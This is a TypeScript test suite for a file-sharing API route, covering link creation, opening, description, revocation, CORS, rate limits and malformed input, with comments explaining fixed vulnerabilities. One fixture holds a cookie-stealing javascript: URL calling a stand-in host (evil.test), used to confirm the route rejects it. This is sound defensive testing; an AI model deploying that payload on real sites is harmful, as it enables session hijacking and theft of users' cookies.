import { describe, it, expect, vi, beforeEach } from 'vitest';
import {
  mockRequest,
  mockResponse,
  mockSupabase,
  type RecordedCall,
} from '../libs/server/src/test-utils';
import { hashShareToken } from '../libs/server/src/share';
import { SHARE_CREATE_LIMIT, SHARE_IP_LIMIT, resetRateLimits } from '../libs/server/src/rate-limit';
import { SITE_ORIGIN } from '../libs/core/src/origins';

const APP_URL = 'https://app.example';
const TOKEN = 'test-token-value';
const FILE_ID = 'file-1';

const { FakeAuthError, authenticateUser, signedIn, db, signedUrl, report } = vi.hoisted(() => ({
  FakeAuthError: class FakeAuthError extends Error {},
  report: vi.fn(async (..._args: unknown[]) => undefined),
  authenticateUser: vi.fn(),
  /** The address of whoever authenticateUser says is signed in. */
  signedIn: { email: 'person@company.com' as string | undefined },
  db: {
    client: null as { from: (t: string) => unknown } | null,
    calls: [] as { table: string; op: string; args?: unknown[] }[],
    storage: { createSignedUrl: vi.fn() },
  },
  signedUrl: vi.fn(),
}));

vi.mock('../libs/server/src/auth', () => ({
  AuthError: FakeAuthError,
  authenticateUser: (...args: unknown[]) => authenticateUser(...args),
  /* Creating a link reads the account's address too, to know a demo account:
     the same mock says who, and a test can say at what address. */
  authenticate: async (...args: unknown[]) => ({
    id: await authenticateUser(...args),
    email: signedIn.email,
  }),
  supabase: {
    from: (table: string) => db.client!.from(table),
    storage: { from: () => db.storage },
  },
}));

vi.mock('../libs/server/src/r2', () => ({
  getS3Client: () => ({}),
  getR2BucketName: () => 'bucket',
}));

vi.mock('../libs/server/src/report', () => ({
  report: (...args: unknown[]) => report(...args),
}));

vi.mock('@aws-sdk/s3-request-presigner', () => ({
  getSignedUrl: (...args: unknown[]) => signedUrl(...args),
}));

import handler from './share';

/* As an upload leaves it: Cloudinary's own host, and the owner's folder in
   the path. */
const STORED_AT = 'https://res.cloudinary.com/demo/raw/upload/v1/users/user-1/report.pdf';

const FILE_ROW = {
  id: FILE_ID,
  name: 'report.pdf',
  size: 1024,
  type: 'application/pdf',
  storage_path: 'users/user-1/report.pdf',
  storage_type: 'cloudinary',
  download_url: STORED_AT,
  user_id: 'user-1',
};

function setup(tables: Record<string, { data?: unknown[] | null; error?: { message: string } }>) {
  const mock = mockSupabase(tables);
  db.client = mock.client;
  db.calls = mock.calls;
}

function liveLink(overrides: Record<string, unknown> = {}) {
  return {
    file_id: FILE_ID,
    expires_at: new Date(Date.now() + 86400_000).toISOString(),
    revoked_at: null,
    ...overrides,
  };
}

const post = (body: unknown) =>
  mockRequest({ method: 'POST', body, headers: { authorization: 'Bearer t', origin: APP_URL } });
const get = (query: Record<string, string>) => mockRequest({ method: 'GET', query });
const del = (query: Record<string, string>) =>
  mockRequest({ method: 'DELETE', query, headers: { authorization: 'Bearer t' } });

function writes(): RecordedCall[] {
  return (db.calls as RecordedCall[]).filter((c) => c.op === 'insert' || c.op === 'update');
}

beforeEach(() => {
  vi.clearAllMocks();
  /* No Dropbox app, as production has none; a test that needs one says so. */
  vi.unstubAllEnvs();
  vi.stubEnv('DROPBOX_APP_KEY', '');
  // The limiters are module-scope singletons: without this, the eleventh test
  // in this file would be the one that finds the create limit spent.
  resetRateLimits();
  authenticateUser.mockResolvedValue('user-1');
  signedIn.email = 'person@company.com';
  signedUrl.mockResolvedValue('https://r2.example/signed');
  db.storage.createSignedUrl.mockResolvedValue({
    data: { signedUrl: 'https://supa.example/signed' },
    error: null,
  });
  setup({ files: { data: [FILE_ROW] }, shared_links: { data: [liveLink()] } });
});

describe('share: creating a link', () => {
  it('rejects an unauthenticated caller', async () => {
    authenticateUser.mockRejectedValue(new FakeAuthError('no token'));
    const res = mockResponse();
    await handler(post({ fileId: FILE_ID }), res);

    expect(res.statusCode).toBe(401);
    expect(writes()).toHaveLength(0);
  });

  it('requires a fileId', async () => {
    const res = mockResponse();
    await handler(post({}), res);
    expect(res.statusCode).toBe(400);
  });

  /* A link opens a file for anyone, on this project's domain, under "Shared
     with you", and a demo account is made for whoever asks: the place to host
     a page that asks for a password. */
  it('refuses a demo account, before it reads anything', async () => {
    signedIn.email = 'demo-1700000000-ab12@example.com';
    const res = mockResponse();
    await handler(post({ fileId: FILE_ID }), res);

    expect(res.statusCode).toBe(403);
    expect(res.body).toMatchObject({ message: expect.stringContaining('demo account') });
    expect(db.calls).toHaveLength(0);
  });

  it('lets an account whose address only starts like a demo one share', async () => {
    signedIn.email = 'demo-anna@company.com';
    const res = mockResponse();
    await handler(post({ fileId: FILE_ID }), res);

    expect(res.statusCode).toBe(201);
  });

  it('refuses to share a file the caller does not own', async () => {
    // The ownership query filters on user_id, so somebody else's file comes
    // back empty. Minting a link here would bypass authentication entirely.
    setup({ files: { data: [] }, shared_links: { data: [] } });
    const res = mockResponse();
    await handler(post({ fileId: 'someone-elses-file' }), res);

    expect(res.statusCode).toBe(404);
    expect(writes()).toHaveLength(0);
  });

  it('refuses a file in Google Drive, whose stored address only its owner can open', async () => {
    setup({
      files: {
        data: [
          {
            ...FILE_ROW,
            storage_type: 'googledrive',
            download_url: 'https://drive.google.com/file/d/abc/view',
          },
        ],
      },
      shared_links: { data: [] },
    });
    const res = mockResponse();
    await handler(post({ fileId: FILE_ID }), res);

    expect(res.statusCode).toBe(422);
    expect((res.body as { message: string }).message).toMatch(/Google Drive/);
    expect(writes()).toHaveLength(0);
  });

  it('still shares a Dropbox file, which stores a link anyone can open', async () => {
    vi.stubEnv('DROPBOX_APP_KEY', 'dropbox-app');
    setup({
      files: { data: [{ ...FILE_ROW, storage_type: 'dropbox' }] },
      shared_links: { data: [] },
    });
    const res = mockResponse();
    await handler(post({ fileId: FILE_ID }), res);

    expect(res.statusCode).toBe(201);
  });

  /* A browser may insert a Dropbox row itself, with any name and any address
     on www.dropbox.com. Where there is no Dropbox app nothing uploaded it, and
     a link to it was someone else's file under "Shared with you". */
  it('makes no link to a Dropbox row where there is no Dropbox app', async () => {
    setup({
      files: { data: [{ ...FILE_ROW, storage_type: 'dropbox' }] },
      shared_links: { data: [] },
    });
    const res = mockResponse();
    await handler(post({ fileId: FILE_ID }), res);

    expect(res.statusCode).toBe(422);
    expect(writes()).toHaveLength(0);
  });

  /* A link is opened on the public site, so that is where its address is.
     It used to be built on the origin of the request that asked for it: a
     preview, a dev server and a native shell were each answered differently,
     a shell's link pointed at the phone that made it until that was caught,
     and a request with no Origin and no deployment behind it was a 500. The
     request is not asked any more. */
  it.each([
    ['the app', APP_URL],
    ['a native shell', 'capacitor://localhost'],
    ['a dev server', 'http://localhost:8100'],
    ['a page on another site', 'https://another.example'],
    ['a caller that names no origin', undefined],
  ])('issues the link on the site when %s asks for it', async (_who, origin) => {
    const res = mockResponse();
    await handler(
      mockRequest({
        method: 'POST',
        body: { fileId: FILE_ID },
        headers: { authorization: 'Bearer t', ...(origin ? { origin } : {}) },
      }),
      res
    );

    expect(res.statusCode).toBe(201);
    const { url } = res.body as { url: string };
    const address = `${SITE_ORIGIN}/s/`;
    expect(url.startsWith(address)).toBe(true);
    expect(url.slice(address.length)).toMatch(/^[A-Za-z0-9_-]{43}$/);
  });

  it('stores only the hash, never the token itself', async () => {
    const res = mockResponse();
    await handler(post({ fileId: FILE_ID }), res);

    const { url } = res.body as { url: string };
    const token = url.split('/s/')[1] ?? '';
    const row = writes()[0]!.args?.[0] as Record<string, unknown>;

    expect(row.token_hash).toBe(hashShareToken(token));
    expect(JSON.stringify(row)).not.toContain(token);
  });

  it('sets an expiry', async () => {
    const res = mockResponse();
    await handler(post({ fileId: FILE_ID, expiresInDays: 3 }), res);

    const { expiresAt } = res.body as { expiresAt: string };
    const days = (new Date(expiresAt).getTime() - Date.now()) / 86400_000;
    expect(days).toBeGreaterThan(2.9);
    expect(days).toBeLessThan(3.1);
  });
});

describe('share: opening a link', () => {
  it('needs no authentication — that is the point', async () => {
    const res = mockResponse();
    await handler(get({ token: TOKEN }), res);

    expect(res.statusCode).toBe(200);
    expect(authenticateUser).not.toHaveBeenCalled();
  });

  it('requires a token', async () => {
    const res = mockResponse();
    await handler(get({}), res);
    expect(res.statusCode).toBe(400);
  });

  it('looks the link up by hash, not by the raw token', async () => {
    await handler(get({ token: TOKEN }), mockResponse());
    const eqCalls = (db.calls as RecordedCall[]).filter((c) => c.op === 'eq');
    expect(JSON.stringify(eqCalls)).not.toContain(TOKEN);
  });

  /* The exact set of fields is the point: nothing of the row but these four.
     The owner's id is in the address all the same. A file is kept in a
     folder named after its account, and a recipient reads that folder in
     every address they are handed, a signed one included. */
  it('returns the file and where it is, and no field about its owner', async () => {
    const res = mockResponse();
    await handler(get({ token: TOKEN }), res);

    expect(res.body).toEqual({
      name: 'report.pdf',
      size: 1024,
      type: 'application/pdf',
      downloadUrl: STORED_AT,
    });
  });

  /* `files.download_url` is written by the browser, under a policy that lets an
     account write anything into its own row, and no constraint checks the
     column. For Cloudinary, Drive and Dropbox the value is handed to the
     recipient exactly as stored — so a `javascript:` URL saved against one's own
     file and then shared is script on this origin, in someone else's session.
     The CSP does not stop it: `script-src` carries 'unsafe-inline', and that is
     what governs javascript: URLs. */
  it('refuses to hand out a stored location that is not an http(s) URL', async () => {
    setup({
      files: {
        data: [
          {
            ...FILE_ROW,
            storage_type: 'cloudinary',
            download_url: 'javascript:fetch("//evil.test?c="+document.cookie)',
          },
        ],
      },
      shared_links: { data: [liveLink()] },
    });

    const res = mockResponse();
    await handler(get({ token: TOKEN }), res);

    expect(res.statusCode).toBe(500);
    expect(JSON.stringify(res.body)).not.toContain('javascript:');
  });

  /* The scheme was all that was asked, and any https address passed it. So a
     row could name a page anywhere, and the site's own Download button, under
     a file's name and size, sent whoever held the link there.

     The provider is the row's writing too, and the row can be rewritten after
     the link is made. So it is read when the link is opened, and a provider
     nobody has heard of is refused with the rest. */
  it.each([
    [
      'a Cloudinary file stored on another site',
      { storage_type: 'cloudinary', download_url: 'https://elsewhere.example/users/user-1/a.pdf' },
    ],
    [
      'a Cloudinary file in another account’s folder',
      {
        storage_type: 'cloudinary',
        download_url: 'https://res.cloudinary.com/demo/raw/upload/v1/users/user-2/a.pdf',
      },
    ],
    [
      'a Dropbox file stored on another site',
      { storage_type: 'dropbox', download_url: 'https://elsewhere.example/s/abc/a.pdf?raw=1' },
    ],
    [
      'a Drive file stored on another site',
      { storage_type: 'googledrive', download_url: 'https://elsewhere.example/file/d/abc/view' },
    ],
    [
      'a file whose provider nobody has heard of',
      { storage_type: 'somewhere', download_url: 'https://elsewhere.example/a.pdf' },
    ],
  ])('refuses to hand out %s', async (_what, stored) => {
    // With an app, so that a Dropbox row reaches the host check.
    vi.stubEnv('DROPBOX_APP_KEY', 'dropbox-app');
    setup({
      files: { data: [{ ...FILE_ROW, ...stored }] },
      shared_links: { data: [liveLink()] },
    });

    const res = mockResponse();
    await handler(get({ token: TOKEN }), res);

    expect(res.statusCode).toBe(500);
    expect(res.body).not.toHaveProperty('downloadUrl');
    expect(JSON.stringify(res.body)).not.toContain(stored.download_url);
  });

  /* What the two providers' own APIs return for a file, and what an upload
     stores. Nothing in either names an account of ours, so its host is all
     there is to hold it to. A link to a Drive file is one made before this
     route stopped making them. */
  it.each([
    ['dropbox', 'https://www.dropbox.com/s/abc/report.pdf?raw=1'],
    ['googledrive', 'https://drive.google.com/file/d/abc/view?usp=drivesdk'],
  ])(
    'hands out the address of a file in %s as it is stored',
    async (storage_type, download_url) => {
      vi.stubEnv('DROPBOX_APP_KEY', 'dropbox-app');
      setup({
        files: { data: [{ ...FILE_ROW, storage_type, download_url }] },
        shared_links: { data: [liveLink()] },
      });

      const res = mockResponse();
      await handler(get({ token: TOKEN }), res);

      expect(res.statusCode).toBe(200);
      expect((res.body as { downloadUrl: string }).downloadUrl).toBe(download_url);
    }
  );

  it('opens no Dropbox row where there is no Dropbox app, and reports nothing', async () => {
    const onDropbox = 'https://www.dropbox.com/s/abc/someone-else.pdf?raw=1';
    setup({
      files: { data: [{ ...FILE_ROW, storage_type: 'dropbox', download_url: onDropbox }] },
      shared_links: { data: [liveLink()] },
    });

    const res = mockResponse();
    await handler(get({ token: TOKEN }), res);

    expect(res.statusCode).toBe(404);
    expect(JSON.stringify(res.body)).not.toContain(onDropbox);
    expect(report).not.toHaveBeenCalled();
  });

  it('answers 404 for a token that was never issued', async () => {
    setup({ files: { data: [FILE_ROW] }, shared_links: { data: [] } });
    const res = mockResponse();
    await handler(get({ token: 'guessed' }), res);
    expect(res.statusCode).toBe(404);
  });

  it('answers 410 for a revoked link', async () => {
    setup({
      files: { data: [FILE_ROW] },
      shared_links: { data: [liveLink({ revoked_at: new Date().toISOString() })] },
    });
    const res = mockResponse();
    await handler(get({ token: TOKEN }), res);

    expect(res.statusCode).toBe(410);
    expect((res.body as { message: string }).message).toMatch(/revoked/i);
  });

  it('answers 410 for an expired link', async () => {
    setup({
      files: { data: [FILE_ROW] },
      shared_links: { data: [liveLink({ expires_at: '2020-01-01T00:00:00.000Z' })] },
    });
    const res = mockResponse();
    await handler(get({ token: TOKEN }), res);

    expect(res.statusCode).toBe(410);
    expect((res.body as { message: string }).message).toMatch(/expired/i);
  });

  it('handles a file deleted after the link was shared', async () => {
    setup({ files: { data: [] }, shared_links: { data: [liveLink()] } });
    const res = mockResponse();
    await handler(get({ token: TOKEN }), res);

    expect(res.statusCode).toBe(404);
    expect((res.body as { message: string }).message).toMatch(/no longer exists/i);
  });

  it('signs a URL for private R2 objects', async () => {
    setup({
      files: { data: [{ ...FILE_ROW, storage_type: 'r2' }] },
      shared_links: { data: [liveLink()] },
    });
    const res = mockResponse();
    await handler(get({ token: TOKEN }), res);

    expect((res.body as { downloadUrl: string }).downloadUrl).toBe('https://r2.example/signed');
  });

  it('signs a URL for private Supabase Storage objects', async () => {
    setup({
      files: {
        data: [
          { ...FILE_ROW, storage_type: 'supabase_storage', storage_path: 'user-1/report.pdf' },
        ],
      },
      shared_links: { data: [liveLink()] },
    });
    const res = mockResponse();
    await handler(get({ token: TOKEN }), res);

    expect((res.body as { downloadUrl: string }).downloadUrl).toBe('https://supa.example/signed');
  });

  /* `storage_path` is the browser's writing too, and for these two providers
     this route signs it with its own credentials, which do not care whose
     object it names. A recipient has already read the path in the signed URL
     they were handed — so a row of their own pointing at it would have turned
     a revoked or expired link into a fresh one, for as long as the file lived. */
  it.each([
    ['r2', 'users/user-2/their-report.pdf'],
    ['supabase_storage', 'user-2/their-report.pdf'],
  ])(
    "refuses to sign a %s path outside the row owner's own storage",
    async (storage_type, storage_path) => {
      setup({
        files: { data: [{ ...FILE_ROW, storage_type, storage_path }] },
        shared_links: { data: [liveLink()] },
      });
      const res = mockResponse();
      await handler(get({ token: TOKEN }), res);

      expect(res.statusCode).toBe(500);
      expect(res.body).not.toHaveProperty('downloadUrl');
      expect(signedUrl).not.toHaveBeenCalled();
      expect(db.storage.createSignedUrl).not.toHaveBeenCalled();
    }
  );
});

/* What the public site renders its share page from, on a server, for whoever
   asks: a person, or a messenger unfurling the link. A signed address in that
   page would be minted for every one of them and cached with it. */
describe('share: describing a link', () => {
  const describing = (query: Record<string, string> = {}) =>
    get({ token: TOKEN, describe: '', ...query });

  it('says what the link holds, and gives no address for it', async () => {
    const res = mockResponse();
    await handler(describing(), res);

    expect(res.statusCode).toBe(200);
    expect(res.body).toEqual({ name: 'report.pdf', size: 1024, type: 'application/pdf' });
    expect(authenticateUser).not.toHaveBeenCalled();
  });

  it('is asked for by the parameter being there, whatever it is set to', async () => {
    const res = mockResponse();
    await handler(describing({ describe: '1' }), res);

    expect(res.body).toEqual({ name: 'report.pdf', size: 1024, type: 'application/pdf' });
  });

  it.each(['r2', 'supabase_storage'])(
    'signs nothing for a file in %s, where every address is a signed one',
    async (storage_type) => {
      setup({
        files: { data: [{ ...FILE_ROW, storage_type }] },
        shared_links: { data: [liveLink()] },
      });
      await handler(describing(), mockResponse());

      expect(signedUrl).not.toHaveBeenCalled();
      expect(db.storage.createSignedUrl).not.toHaveBeenCalled();
    }
  );

  /* The answer above is made from three columns. Asking for no others is what
     keeps it that way: where the file is kept and whose it is never reach
     this function, so an edit to the answer cannot hand them out. */
  it('asks the database for what it answers with, and not for where the file is', async () => {
    await handler(describing(), mockResponse());

    const select = (db.calls as RecordedCall[]).find(
      (c) => c.table === 'files' && c.op === 'select'
    );
    expect(select?.args).toEqual(['id, name, size, type']);
  });

  it('still reads the whole row when the link is opened', async () => {
    await handler(get({ token: TOKEN }), mockResponse());

    const select = (db.calls as RecordedCall[]).find(
      (c) => c.table === 'files' && c.op === 'select'
    );
    expect(String(select?.args?.[0])).toContain('storage_path');
  });

  /* A link that would not open is not described either: the page that asks
     is the page that would offer the download. */
  it.each([
    ['a token that was never issued', { shared_links: { data: [] } }, 404],
    [
      'a revoked link',
      { shared_links: { data: [liveLink({ revoked_at: new Date().toISOString() })] } },
      410,
    ],
    [
      'an expired link',
      {
        shared_links: {
          data: [liveLink({ expires_at: new Date(Date.now() - 1000).toISOString() })],
        },
      },
      410,
    ],
    ['a file deleted since', { files: { data: [] } }, 404],
  ])('refuses %s as it does when the link is opened', async (_what, tables, status) => {
    setup({ files: { data: [FILE_ROW] }, shared_links: { data: [liveLink()] }, ...tables });
    const res = mockResponse();
    await handler(describing(), res);

    expect(res.statusCode).toBe(status);
    expect(res.body).not.toHaveProperty('name');
  });

  it('requires a token, like opening', async () => {
    const res = mockResponse();
    await handler(get({ describe: '' }), res);
    expect(res.statusCode).toBe(400);
  });
});

/* The site is another origin, and its share page asks for the file from the
   visitor's browser. It is given reading and nothing else. */
describe('share: the public site, reading from a browser', () => {
  const headersSetOn = (res: ReturnType<typeof mockResponse>) =>
    Object.fromEntries(
      (res.setHeader as unknown as { mock: { calls: [string, string][] } }).mock.calls
    );

  it('may read a link', async () => {
    const res = mockResponse();
    await handler(
      mockRequest({ method: 'GET', query: { token: TOKEN }, headers: { origin: SITE_ORIGIN } }),
      res
    );

    expect(res.statusCode).toBe(200);
    expect(headersSetOn(res)['Access-Control-Allow-Origin']).toBe(SITE_ORIGIN);
  });

  /* Making a link and revoking one both carry a token, and a request that
     carries one is preflighted. This is the answer to that preflight. */
  it('is not told it may send a token, so it can neither make a link nor revoke one', async () => {
    const res = mockResponse();
    await handler(mockRequest({ method: 'OPTIONS', headers: { origin: SITE_ORIGIN } }), res);

    expect(res.statusCode).toBe(204);
    expect(headersSetOn(res)['Access-Control-Allow-Headers']).toBeUndefined();
    expect(headersSetOn(res)['Access-Control-Allow-Methods']).toBe('GET, OPTIONS');
  });

  it('leaves any other site unanswered', async () => {
    const res = mockResponse();
    await handler(
      mockRequest({
        method: 'GET',
        query: { token: TOKEN },
        headers: { origin: 'https://another.example' },
      }),
      res
    );

    expect(headersSetOn(res)['Access-Control-Allow-Origin']).toBeUndefined();
  });
});

describe('share: revoking a link', () => {
  it('rejects an unauthenticated caller', async () => {
    authenticateUser.mockRejectedValue(new FakeAuthError('no token'));
    const res = mockResponse();
    await handler(del({ id: 'link-1' }), res);
    expect(res.statusCode).toBe(401);
  });

  it('requires an id', async () => {
    const res = mockResponse();
    await handler(del({}), res);
    expect(res.statusCode).toBe(400);
  });

  it('marks the link revoked rather than deleting the row', async () => {
    setup({ shared_links: { data: [{ id: 'link-1' }] } });
    const res = mockResponse();
    await handler(del({ id: 'link-1' }), res);

    expect(res.statusCode).toBe(200);
    const update = writes()[0]!.args?.[0] as Record<string, unknown>;
    expect(update.revoked_at).toBeTruthy();
    expect((db.calls as RecordedCall[]).some((c) => c.op === 'delete')).toBe(false);
  });

  it('does not revoke a link belonging to somebody else', async () => {
    // The update filters on created_by, so another owner's row matches nothing.
    setup({ shared_links: { data: [] } });
    const res = mockResponse();
    await handler(del({ id: 'not-mine' }), res);
    expect(res.statusCode).toBe(404);
  });
});

describe('share: method routing', () => {
  it('refuses anything else', async () => {
    const res = mockResponse();
    await handler(mockRequest({ method: 'PATCH' }), res);
    expect(res.statusCode).toBe(405);
  });
});

describe('share: rate limiting', () => {
  /** A POST from a given address, so the per-address limit can be isolated. */
  const postFrom = (ip: string) =>
    mockRequest({
      method: 'POST',
      body: { fileId: FILE_ID },
      headers: { authorization: 'Bearer t', origin: APP_URL, 'x-forwarded-for': ip },
    });

  beforeEach(() => {
    setup({ files: { data: [{ id: FILE_ID }] }, shared_links: { data: [] } });
  });

  it('refuses to keep minting links for one account', async () => {
    for (let i = 0; i < SHARE_CREATE_LIMIT; i++) {
      const ok = mockResponse();
      await handler(post({ fileId: FILE_ID }), ok);
      expect(ok.statusCode).toBe(201);
    }

    const res = mockResponse();
    await handler(post({ fileId: FILE_ID }), res);

    expect(res.statusCode).toBe(429);
    // Nothing was written: the refusal happens before the insert, not after.
    expect(writes()).toHaveLength(SHARE_CREATE_LIMIT);
  });

  it('says when to try again', async () => {
    for (let i = 0; i <= SHARE_CREATE_LIMIT; i++) {
      await handler(post({ fileId: FILE_ID }), mockResponse());
    }
    const res = mockResponse();
    await handler(post({ fileId: FILE_ID }), res);

    /* By name rather than by position: every answer also carries the CORS
       headers now, and which one lands first is not what this test is about. */
    const calls = (res.setHeader as unknown as { mock: { calls: string[][] } }).mock.calls;
    const retryAfter = calls.find(([header]) => header === 'Retry-After');

    expect(retryAfter).toBeDefined();
    expect(Number(retryAfter?.[1])).toBeGreaterThan(0);
    expect(Number(retryAfter?.[1])).toBeLessThanOrEqual(60);
  });

  it('charges the account, not the address it happens to share', async () => {
    for (let i = 0; i < SHARE_CREATE_LIMIT; i++) {
      await handler(post({ fileId: FILE_ID }), mockResponse());
    }

    // Same address, different account — an office behind one NAT.
    authenticateUser.mockResolvedValue('user-2');
    const res = mockResponse();
    await handler(post({ fileId: FILE_ID }), res);

    expect(res.statusCode).toBe(201);
  });

  it('still lets the owner revoke a link after the create limit is spent', async () => {
    // Revocation is the brake for a link that got out. Refusing it would leave
    // that link live for exactly as long as the refusal lasted.
    for (let i = 0; i < SHARE_CREATE_LIMIT + 1; i++) {
      await handler(post({ fileId: FILE_ID }), mockResponse());
    }

    setup({ shared_links: { data: [{ id: 'link-1' }] } });
    const res = mockResponse();
    await handler(del({ id: 'link-1' }), res);

    expect(res.statusCode).toBe(200);
  });

  it('caps every method for one address, including the anonymous one', async () => {
    for (let i = 0; i < SHARE_IP_LIMIT; i++) {
      await handler(postFrom('203.0.113.9'), mockResponse());
    }

    // Opening a link needs no token, so the address is the only limit it has.
    const res = mockResponse();
    await handler(
      mockRequest({
        method: 'GET',
        query: { token: TOKEN },
        headers: { 'x-forwarded-for': '203.0.113.9' },
      }),
      res
    );

    expect(res.statusCode).toBe(429);
  });

  it('refuses before it checks the token, so an anonymous flood costs nothing', async () => {
    for (let i = 0; i < SHARE_IP_LIMIT; i++) {
      await handler(postFrom('198.51.100.4'), mockResponse());
    }

    authenticateUser.mockClear();
    const res = mockResponse();
    await handler(postFrom('198.51.100.4'), res);

    expect(res.statusCode).toBe(429);
    expect(authenticateUser).not.toHaveBeenCalled();
  });

  it('leaves other addresses alone', async () => {
    for (let i = 0; i < SHARE_IP_LIMIT; i++) {
      await handler(postFrom('203.0.113.9'), mockResponse());
    }

    authenticateUser.mockResolvedValue('user-2');
    const res = mockResponse();
    await handler(postFrom('192.0.2.7'), res);

    expect(res.statusCode).toBe(201);
  });
});

describe('a request that cannot be one is refused, not failed', () => {
  const MALFORMED = {
    error: { message: 'invalid input syntax for type uuid: "x"', code: '22P02' } as {
      message: string;
    },
  };

  it('answers 400 to a POST with no body at all', async () => {
    setup({});
    const res = mockResponse();

    await handler(post(undefined), res);

    expect(res.statusCode).toBe(400);
    expect(res.body).toEqual({ message: 'fileId is required' });
  });

  it('answers 400 to a fileId that is not text', async () => {
    setup({});
    const res = mockResponse();

    await handler(post({ fileId: 42 }), res);

    expect(res.statusCode).toBe(400);
  });

  it('answers 404 to a file id the database cannot read as one', async () => {
    setup({ files: MALFORMED });
    const res = mockResponse();

    await handler(post({ fileId: 'not-a-uuid' }), res);

    expect(res.statusCode).toBe(404);
    expect(res.body).toEqual({ message: 'File not found' });
    expect(writes()).toHaveLength(0);
  });

  it('answers 404 to revoking a link id the database cannot read as one', async () => {
    setup({ shared_links: MALFORMED });
    const res = mockResponse();

    await handler(del({ id: 'not-a-uuid' }), res);

    expect(res.statusCode).toBe(404);
    expect(res.body).toEqual({ message: 'Share link not found' });
  });

  it('tells whoever opens a link that it failed, and not what the database said', async () => {
    setup({ shared_links: { error: { message: 'relation "shared_links" is locked' } } });
    const res = mockResponse();

    await handler(get({ token: 'some-token' }), res);

    expect(res.statusCode).toBe(500);
    expect(JSON.stringify(res.body)).not.toContain('shared_links');
    expect(res.body).toEqual({ message: 'The link could not be opened. Try again in a moment.' });
  });

  it('still tells the owner what failed when a link could not be made', async () => {
    setup({ files: { error: { message: 'connection reset' } } });
    const res = mockResponse();

    await handler(post({ fileId: FILE_ID }), res);

    expect(res.statusCode).toBe(500);
    expect(res.body).toEqual({ message: 'Failed to read file: connection reset' });
  });
});
